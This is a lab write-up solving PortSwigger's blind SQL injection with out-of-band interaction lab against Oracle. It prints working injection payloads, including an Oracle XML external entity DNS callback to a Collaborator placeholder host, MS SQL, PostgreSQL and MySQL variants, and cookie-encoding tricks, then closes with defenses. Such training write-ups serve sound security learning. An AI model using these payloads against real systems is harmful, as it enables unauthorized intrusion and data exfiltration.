# Blind SQL injection with out-of-band (OAST) interaction

**Lab:** PortSwigger Web Security Academy, *SQL injection: blind, out-of-band interaction* (Practitioner)  
**Database:** Oracle  
**Injection point:** the `TrackingId` cookie  
**Goal:** prove the injection by making the database trigger a DNS lookup to a server I control (Burp Collaborator).  
**Solved:** December 19, 2026

> Authorized PortSwigger training lab. The lab instance URL and the Collaborator
> subdomains are randomized per session and expire, so nothing here is a real
> secret.

---

## What's actually going on here

Same tracking cookie as the other blind labs, but with one twist: the
query runs **asynchronously** on a separate thread, and the response never
changes based on it.

That kills every technique I'd used so far:

- No data comes back, so UNION and conditional responses are out.
- No error surfaces, so conditional errors are out.
- The response timing doesn't move, so time delays are out.

There is no in-band feedback, meaning nothing in the normal request and response
tells me what happened. The query is still injectable, but the app behaves
identically whether my injection runs or fails.

So the only signal left is one I create **outside** the HTTP response entirely.
If I can make the database reach out over the network to a server I own, the
request itself is my proof. That's "out-of-band," or OAST (out-of-band
application security testing). The tool for it is **Burp Collaborator**: a server
that hands me a unique subdomain and logs any DNS or HTTP interaction it
receives. DNS is the most reliable choice here, because most networks let DNS out
freely.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/oob-interaction-flow-dark.svg">
  <img alt="The path that worked, as a system. In Burp I send the payload, the web app runs the tracking query, the Oracle database fetches my URL, public DNS resolves my subdomain, and the hit lands at Burp Collaborator, which is my own server. The in-band HTTP response never changes and carries no signal, so the DNS hit is the whole proof." src="images/oob-interaction-flow-light.svg">
</picture>

---

## Step 1. Get a Collaborator address

In Burp (Professional, Collaborator is a Pro feature), open the **Collaborator**
tab and click **Copy to clipboard**. That gives me a unique `...oastify.com`
subdomain. Anything that resolves it shows up in the Collaborator tab. I keep
**Polling automatically** on, so interactions appear on their own. That address
is both my target and my proof.

This lab is what finally pushed me to start the Burp Suite Professional free
trial, since Collaborator is Pro only. I wish I'd done it a lab or two earlier.
The [previous lab](blind-sqli-time-delays.md)'s Intruder brute force crawled under Community's request
throttling, and Pro runs that without the artificial slowdown.

---

## Step 2. Fingerprint the database through the OOB channel

Here's the thing about a fully blind out-of-band bug: I can't fingerprint the
database the usual way, by reading an error or a changed response, because
there's no feedback. So the Collaborator *is* my fingerprint.

The [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
lists a DNS-lookup payload per engine.
I fired them one at a time into the `TrackingId` cookie and polled after each:

- **MS SQL Server** (`xp_dirtree`): nothing.
- **PostgreSQL** (`copy ... to program 'nslookup ...'`): nothing (needs superuser).
- **MySQL** (`LOAD_FILE` on a UNC path): nothing (Windows only).
- **Oracle**: hit.

A DNS interaction landing *is* the fingerprint. The payload that fires tells me
the engine. This one was Oracle.

---

## Step 3. Build the Oracle payload

Oracle's reliable DNS trick abuses its XML parser. `EXTRACTVALUE` parses an XML
document, and if that document declares an **external entity** pointing at my
Collaborator host, Oracle resolves it, which means a DNS lookup:

```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://YOUR-ID.oastify.com/"> %remote;]>'),'/l') FROM dual--
```

Piece by piece:

| Fragment | What it does |
|---|---|
| `'` | closes the string the app opened |
| `UNION SELECT ... FROM dual` | stitches on my own SELECT (Oracle needs `FROM dual` for a bare SELECT) |
| `EXTRACTVALUE(xmltype('...'),'/l')` | parses my XML, which is what triggers entity resolution |
| `<!ENTITY % remote SYSTEM "http://...">` ... `%remote;` | the external entity: resolving it forces the DNS lookup to my host |
| `--` | comments out the app's trailing quote |

Pasting it raw into the cookie doesn't work, because a couple of characters get
mangled on the way through the HTTP layer (see mistakes). Encoded for the cookie,
the live version is:

```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://YOUR-ID.oastify.com/"> %25remote%3b]>'),'/l') FROM dual--
```

![The payload in the TrackingId cookie on a request that returns 200](images/oob-request-200.png)

---

## Step 4. Fire it and poll

Send the request, and the interaction shows up in the Collaborator tab (for me it
was immediate). A row with **Type: DNS** and my subdomain means the database
reached out. That's the solve: the lab flips to
**Solved** as soon as the lookup lands.

![DNS interactions received in Burp Collaborator](images/oob-collaborator-dns.png)

![Lab solved](images/oob-solved.png)

---

## Mistakes I actually made

**1. I kept firing at a request that never ran the query.** This cost me the most
time by far. I was resending the `/my-account` request, which 302-redirects to
`/login` because I'm not logged in. On that redirect the app bounces before the
tracking code ever runs, so my payload never touched the database. The moment I
used a normal page that returns **200** (a `/filter?category=...` request), the
lookup fired instantly. The lesson that stuck: the injection only matters on a
request that actually reaches the vulnerable code path. A correct payload pointed
at the wrong request looks exactly like a broken one, zero feedback either way.

**2. A semicolon inside a cookie is a delimiter.** My payload contains
`%remote;`, and a raw `;` in a `Cookie` header splits it into two cookies,
truncating my value mid-payload. The fix is to URL-encode it as `%3b` so it
survives as part of the value and decodes back to `;` on the server.

**3. Literal percent signs need encoding too.** The parameter-entity `%`
characters have to be sent as `%25`, or the server's URL-decoder trips over `%re`
as a malformed escape and corrupts the XML. The catch: encode the *literal* `%`
signs, but not the `%` that's already part of `%3b`. I briefly double-encoded it
to `%253b`, which decodes to a literal `%3b` instead of `;`, and the entity
silently never fires. Burp's **Decoder** (decode as URL) is the fast way to
confirm your cookie decodes to clean XML before you waste another send.

---

## Reusable OOB payload block

```sql
-- Oracle DNS lookup (XML external entity via EXTRACTVALUE)
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-ID/"> %remote;]>'),'/l') FROM dual--

-- Other engines' DNS payloads (from the PortSwigger cheat sheet):
-- MS SQL:     '; exec master..xp_dirtree '//BURP-COLLABORATOR-ID/a'--
-- PostgreSQL: copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-ID'   (needs superuser)
-- MySQL:      LOAD_FILE('\\\\BURP-COLLABORATOR-ID\\a')                        (Windows only)
```

- In a cookie, encode `;` as `%3b` and literal `%` as `%25`.
- No in-band feedback means you fingerprint the engine by **which payload triggers
  a Collaborator hit**, not by reading responses.

---

## How you defend against it

- **Parameterized queries.** Same root fix as every injection: send the query and
  the cookie value separately, so the value is never parsed as SQL. No injection
  point, no out-of-band lookup.
- **Egress filtering.** The attack depends on the database being able to make
  outbound DNS and network requests. A database server has no business initiating
  arbitrary outbound connections, so lock that down. It doesn't fix the injection,
  but it removes this exfiltration channel.
- **Least privilege and patching.** The app's database account shouldn't have
  functions like Oracle's XML entity resolution within reach, and keeping the
  engine patched closes known out-of-band tricks.

What makes this one stick with me: the app looked *completely* safe from the
outside. No data, no error, no timing difference. The vulnerability was invisible
in every channel I could see, and the only way to prove it was to make the
database phone home. Good reminder that "I can't see a difference in the response"
is not the same as "it's not vulnerable."
